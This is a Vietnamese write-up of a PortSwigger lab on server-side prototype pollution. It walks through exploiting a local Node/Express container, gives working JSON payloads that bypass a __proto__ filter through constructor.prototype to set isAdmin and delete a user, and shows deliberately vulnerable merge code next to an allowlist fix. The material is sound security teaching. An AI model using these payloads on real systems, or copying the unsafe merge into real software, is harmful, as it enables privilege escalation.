# Lab: Bypassing flawed input filters for server-side prototype pollution (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Node.js/Express + Docker)
>
> **Format lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** tìm *prototype pollution source* (nguồn ô nhiễm nguyên mẫu) để thêm thuộc tính tùy ý vào `Object.prototype` **dù input filter lọc bỏ `__proto__`**, nhận diện *gadget* (thủ thuật khai thác) leo thang đặc quyền, vào admin panel và xóa user `carlos`.
> **Tài khoản:** đăng nhập bằng `wiener:peter`.
> **Kiến thức nền:** [Server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side) (mục *JSON spaces override* và *Bypassing input filters*).

Bản tái hiện white-box: thay vì mò đen (black-box), bạn đọc đúng đoạn code khiến lab giải được — filter khiếm khuyết, hàm merge không an toàn và các gadget đọc qua chuỗi prototype — rồi tái hiện đúng từng byte solution chính thức vào container của chính mình.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up -d --build
```

| Service | URL | Vai trò |
|---|---|---|
| `lab` | http://localhost:4600 | Server **lỗ hổng** (`server.js`) — mục tiêu tấn công |
| `lab-secure` | http://localhost:4601 | Server **đã vá** (`secure-server.js`) — so sánh, xem bản sửa |

Đăng nhập tại http://localhost:4600/login bằng `wiener:peter`, submit form địa chỉ ở trang **My account** — đó chính là request `POST /my-account/change-address` mà cả lab xoay quanh.

```bash
docker compose logs -f lab          # xem merge chạy phía server
docker compose restart lab          # reset ô nhiễm (xem ghi chú dưới)
py tests\verify_filter_bypass.py    # chạy lại toàn bộ chuỗi (16 kiểm tra, RESULT: SOLVED)
```

> ⚠ **Ô nhiễm nằm trong bộ nhớ (in-memory).** Giống nút *"Restart the lab"* trên banner của lab thật (PortSwigger cung cấp vì khi test prototype pollution bạn có thể làm hỏng cả app), restart container sẽ reset toàn bộ: `docker compose restart lab`. Bản local bổ sung endpoint `POST /reset` (tác dụng y hệt — khôi phục users, sessions *và* `Object.prototype`); script verify gọi nó trước nên chuỗi tấn công chạy lại được bao nhiêu lần tùy thích.

> **Pin phiên bản cố ý:** `node:14-alpine` + `express` **4.17.1** (chính xác, không `^`). Trên Node/Express mới hơn các gadget này đã được vá và lab KHÔNG chạy — đừng "nâng cấp".

---

## 2. Thử thách

Lab gốc dựng trên Node.js + Express và "unsafely merges user-controllable input into a server-side JavaScript object" — Merge không an toàn đầu vào do người dùng kiểm soát vào object phía server. Toàn bộ nằm ở endpoint đổi địa chỉ:

- Trang **My account** submit JSON **phẳng** tới `POST /my-account/change-address`.
- Handler: (1) làm sạch body bằng filter kiểu **danh sách chặn** (blocklist) — chỉ strip đệ quy key `__proto__`; (2) **merge đệ quy** phần còn lại vào user object của phiên; (3) trả JSON chứa `isAdmin: !!user.isAdmin`.

Hai khó điểm của lab:

1. **Phát hiện kiểu mù.** Server không có console cho bạn xem — cần một *bộ dò (detector)*. Express đọc setting `json spaces` qua `app.get()` bằng cách đi chuỗi prototype, nên ô nhiễm `Object.prototype["json spaces"]` sẽ làm **mọi** phản hồi JSON thụt lề — phép thử không cần thấy nội bộ server.
2. **Filter chặn đường phổ biến nhất.** Key `__proto__` bị strip im lặng, nhưng JavaScript còn một đường thứ hai tới chính `Object.prototype`: `constructor` → `prototype`. Blocklist chỉ vá một cách viết trong khi ngôn ngữ có hai cách viết cho cùng một object.

Và gadget: **không user object nào có thuộc tính riêng `isAdmin`** — cả cổng admin lẫn phản hồi JSON đều đọc `user.isAdmin` **qua chuỗi prototype**, nên ô nhiễm `Object.prototype.isAdmin = true` biến *mọi* user thành admin.

Chi tiết white-box quan trọng: module `server.js` **cố ý không dùng `'use strict'`** — dòng `dst[k] = dst[k] || {}` của merge khi gặp property `prototype` **không thể ghi** (non-writable) của constructor `Object` thật chỉ được *bỏ qua im lặng* nhờ chế độ sloppy; nếu strict thì sẽ văng `TypeError: Cannot assign to read only property 'prototype'` và lab hỏng.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — khảo sát tính năng đổi địa chỉ

Đăng nhập `wiener:peter`, vào **My account**, submit form địa chỉ và bắt request trong proxy (Burp → HTTP history → Repeater). Body là JSON phẳng:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"..."}
```

### Bước 2 — probe `__proto__` (bị filter chặn)

Thêm property `__proto__` kèm bộ dò `json spaces`:

```http
POST /my-account/change-address HTTP/1.1
Host: localhost:4600
Cookie: session=<session của bạn>
Content-Type: application/json

{"address_line_1":"X","__proto__":{"json spaces":10}}
```

**Phản hồi: vẫn compact (không thụt lề).** Filter đã strip im lặng key `__proto__`, không có gì bị ô nhiễm. Chính câu trả lời "im lặng" này là manh mối: có thứ gì đó đang làm sạch input → hãy tìm *đường khác* tới prototype.

### Bước 3 — bypass qua `constructor.prototype` (bộ dò sáng đèn)

```http
POST /my-account/change-address HTTP/1.1
Host: localhost:4600
Cookie: session=<session của bạn>
Content-Type: application/json

{"address_line_1":"X","constructor":{"prototype":{"json spaces":10}}}
```

**Phản hồi: thụt lề đúng 10 dấu cách** — ngay chính response đó, vì ô nhiễm xảy ra *trước* khi `res.json()` chạy:

```
{
          "username": "wiener",
          "firstname": "Peter",
          ...
          "isAdmin": false
}
```

`Object.prototype` đã bị ô nhiễm. Filter đã bị vượt qua.

### Bước 4 — nhận diện gadget

Phản hồi JSON chứa `"isAdmin": false`. Đọc source thấy không user nào gán `isAdmin` — giá trị này được **kế thừa qua chuỗi prototype**. Đó là gadget leo thang đặc quyền (privilege escalation): độc hóa prototype thì thuộc tính lật lên `true` cho tất cả mọi user.

### Bước 5 — leo thang đặc quyền

```http
POST /my-account/change-address HTTP/1.1
Host: localhost:4600
Cookie: session=<session của bạn>
Content-Type: application/json

{"address_line_1":"X","constructor":{"prototype":{"isAdmin":true}}}
```

Phản hồi: `"isAdmin": true`. Load lại **My account** — header xuất hiện link **Admin panel** cho user `wiener` bình thường.

### Bước 6 — xóa carlos và hoàn thành

Vào `/admin` (200 — cổng đã mở), bấm **Delete** trên `carlos` (`POST /admin/delete` → `username=carlos`), trang chủ lật sang **"Solved - congratulations!"**.

Bản ghi thô cả chuỗi: [evidence/raw-filter-bypass-transcript.txt](evidence/raw-filter-bypass-transcript.txt).

> ⚠ Ô nhiễm nằm trong bộ nhớ — làm hỏng gì thì `docker compose restart lab` (hoặc `POST /reset`) để bắt đầu sạch.

---

## 4. White-box: code lỗ hổng

Tất cả nằm trong [`server.js`](server.js). Endpoint bị tấn công:

```js
app.post('/my-account/change-address', (req, res) => {
    const user = getSession(req).user;
    if (!user) return res.status(401).json({ error: 'Not logged in' });

    const cleaned = stripUnsafeKeys(req.body);  // 1. filter khiếm khuyết
    merge(user, cleaned);                        // 2. merge không an toàn
                                                 // 3. sink phát hiện bên dưới
    res.json({
        username: user.username, /* ... address fields ... */
        isAdmin: !!user.isAdmin                  // ← đọc gadget
    });
});
```

**Filter khiếm khuyết** — danh sách chặn chỉ strip key `__proto__`:

```js
function stripUnsafeKeys(obj) {
    if (Array.isArray(obj)) return obj.map(stripUnsafeKeys);
    if (obj !== null && typeof obj === 'object') {
        const out = {};
        for (const k of Object.keys(obj)) { if (k === '__proto__') continue; out[k] = stripUnsafeKeys(obj[k]); }
        return out;
    }
    return obj;
}
```

**Merge không an toàn** — pattern giữ-giá-truthy `dst[k] = dst[k] || {}` chính là thứ đưa đường `constructor.prototype` chạm tới `Object.prototype`:

```js
function isMergeable(v) { return v !== null && typeof v === 'object' && !Array.isArray(v); }
function merge(dst, src) {
    for (const k of Object.keys(src)) {
        if (isMergeable(src[k])) { dst[k] = dst[k] || {}; merge(dst[k], src[k]); }
        else { dst[k] = src[k]; }
    }
}
```

Tự đi tay payload `constructor` sẽ thấy ngay:

```text
merge(user, {"constructor": {"prototype": {"json spaces": 10}}})
  k = "constructor"  →  user["constructor"] = Object (constructor thật, truthy → giữ nguyên)
      merge(Object, {"prototype": {...}})
        k = "prototype"  →  Object["prototype"] = Object.prototype (thật, truthy → giữ nguyên)
                            (property non-writable — phép gán bị BỎ QUA im lặng vì module không strict)
            merge(Object.prototype, {"json spaces": 10})
              →  Object.prototype["json spaces"] = 10   ← BỊ Ô NHIỄM
```

Hai gadget đọc qua chuỗi prototype sau đó:

```js
// gadget 1 (detector): res.json() thụt lề theo app.get('json spaces') → 10
// gadget 2 (leo thang): không user nào có isAdmin riêng
if (!session.user.isAdmin) return res.redirect(302, '/');   // cổng GET /admin
```

Ghi chú parser: `express.json()` dùng `JSON.parse`, tạo ra property **riêng (own)** `"__proto__"` dạng data property (không kích hoạt accessor) — vì vậy `Object.keys(req.body)` nhìn thấy nó để filter strip. Điều đó cũng giải thích vì sao body `__proto__` đúng nghĩa sẽ độc hóa bất kỳ merge nào *không* có filter.

---

## 5. Cách khắc phục

**Nguyên nhân gốc (hai lỗi cộng hưởng):**

1. *Merge tùy ý*: mọi key của JSON do người dùng kiểm soát đều bị merge đệ quy vào object phía server — không có lý do gì `sessionId`, `__proto__` hay `constructor` phải được coi là dữ liệu của user object.
2. *Làm sạch kiểu danh sách chặn*: chỉ liệt kê một key nguy hiểm (`__proto__`) và bỏ sót đúng bí danh của nó (`constructor` → `prototype`).

**Bản vá ([`secure-server.js`](secure-server.js), cổng 4601):** không merge key tùy ý nữa. Handler chỉ chép **đúng 5 trường địa chỉ đã biết**, và chỉ khi giá trị là chuỗi — **danh sách cho phép (allowlist)**:

```js
const ADDRESS_FIELDS = ['address_line_1', 'address_line_2', 'city', 'postcode', 'country'];

for (const field of ADDRESS_FIELDS) {
    const value = req.body[field];
    if (typeof value === 'string') user[field] = value;
}
```

| Payload tấn công | Lỗ hổng (:4600) | Đã vá (:4601) |
|---|---|---|
| `{"constructor":{"prototype":{"json spaces":10}}}` | phản hồi thụt lề 10 dấu cách | phản hồi vẫn compact |
| `{"constructor":{"prototype":{"isAdmin":true}}}` | `"isAdmin": true`, `/admin` 200 | `"isAdmin": false`, `/admin` 302 |
| `{"__proto__":{"json spaces":10}}` | bị filter strip (không ô nhiễm) | bị allowlist bỏ qua (không ô nhiễm) |

**Theo hướng dẫn "Preventing vulnerabilities" của PortSwigger, phòng thủ theo tầng:**

- **Làm sạch key trước khi merge (sanitize keys)** — chặn *cả hai* đường (`__proto__` *và* `constructor` → `prototype`); tốt hơn nữa: **allowlist** các key kỳ vọng như bản vá.
- **Ngăn sửa object nguyên mẫu** — `Object.freeze(Object.prototype)` để mọi ý đồ ô nhiễm đều fail ồn ào.
- **Ngăn kế thừa** — dùng object null-prototype (`Object.create(null)`) làm đích/nguồn merge, hoặc `Map` thay object thường, để key độc hại không thể resolve qua chuỗi prototype.

---

## 6. Checklist học tập

- [ ] Giải thích vì sao prototype pollution phía server là "mù" và bộ dò `json spaces` của Express hoạt động thế nào.
- [ ] Giải thích vì sao strip `__proto__` là chưa đủ — đường `constructor.prototype` tới `Object.prototype`.
- [ ] Tự tay mô phỏng từng bước merge với payload `constructor.prototype` (kể cả chi tiết non-writable / không strict).
- [ ] Nhận diện gadget `isAdmin` qua trường `"isAdmin": false` trong phản hồi JSON.
- [ ] Leo thang đặc quyền, vào `/admin`, xóa `carlos`, xác nhận banner solved.
- [ ] Chứng minh bản vá allowlist chặn cả `__proto__` lẫn `constructor.prototype` (chạy verify xem 16/16 kiểm tra).
- [ ] Nêu đủ các lớp phòng thủ PortSwigger khuyến nghị: sanitize keys, freeze `Object.prototype`, null-prototype objects / `Map`, allowlist.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Bypassing flawed input filters for server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-bypassing-flawed-input-filters-for-server-side-prototype-pollution).*
